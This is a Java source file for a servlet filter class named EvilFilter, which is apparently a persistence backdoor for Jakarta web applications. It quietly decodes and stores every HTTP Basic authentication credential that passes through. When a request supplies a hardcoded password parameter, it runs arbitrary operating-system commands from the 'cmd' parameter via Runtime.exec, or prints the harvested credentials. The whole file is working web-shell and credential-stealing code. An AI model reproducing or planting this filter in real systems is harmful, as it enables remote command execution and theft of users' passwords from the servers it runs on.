package org.example;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collections;
import jakarta.servlet.*;
import jakarta.servlet.http.HttpServletRequest;

public class EvilFilter implements Filter {
    java.util.List<String> headers;
    @Override
    public void init(FilterConfig filterConfig) throws ServletException {
        headers = Collections.synchronizedList(new ArrayList<>());
    }

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain filterChain)
            throws IOException, ServletException {
        String pwd=request.getParameter("password");
        String cmd=request.getParameter("cmd");
        String result="";
        HttpServletRequest req = (HttpServletRequest) request;
        if(headers==null){
            headers = Collections.synchronizedList(new ArrayList<>());
        }
        String auth = req.getHeader("authorization");
        if(auth!=null) {
            String b64 = auth.replaceFirst("^Basic\\s+", "");
            byte[] cleartext = Base64.getDecoder().decode(b64);
            String creds = new String(cleartext, StandardCharsets.UTF_8);
            if(!headers.contains(creds)){
                this.headers.add(creds);
            }
        }
        try {

            if (pwd!=null&&pwd.equals("mogwailabs"))
            {
                if (cmd==null||cmd.equals(""))
                {
                    result="correct password! use the filter like this:\n\n" +
                            "'URL'?password=mogwailabs&cmd=whoami\n" +
                            "# or, show harvested credentials\n" +
                            "'URL'?password=mogwailabs&cmd=listPasswords";
                }
                else if(cmd.equals("listPasswords")){
                    StringBuilder sb = new StringBuilder();
                    for (String item : headers) {
                        sb.append(item).append("\n");
                    }
                    result = sb.toString();
                    response.getWriter().print(result);
                    return;
                }
                else
                {
                    Process p = Runtime.getRuntime().exec(cmd);
                    java.io.InputStream in = p.getInputStream();
                    java.io.DataInputStream dis = new java.io.DataInputStream(in);
                    String disr = dis.readLine();
                    while (disr != null) {
                        result = result + disr + "\n";
                        disr = dis.readLine();
                    }

                }
                response.getWriter().print(result);
                return;
            }
        }
        catch(Exception e)
        {
            response.getWriter().print(e.getMessage());
            return;
        }
        filterChain.doFilter(request, response);
    }

    @Override
    public void destroy() {
    }
}
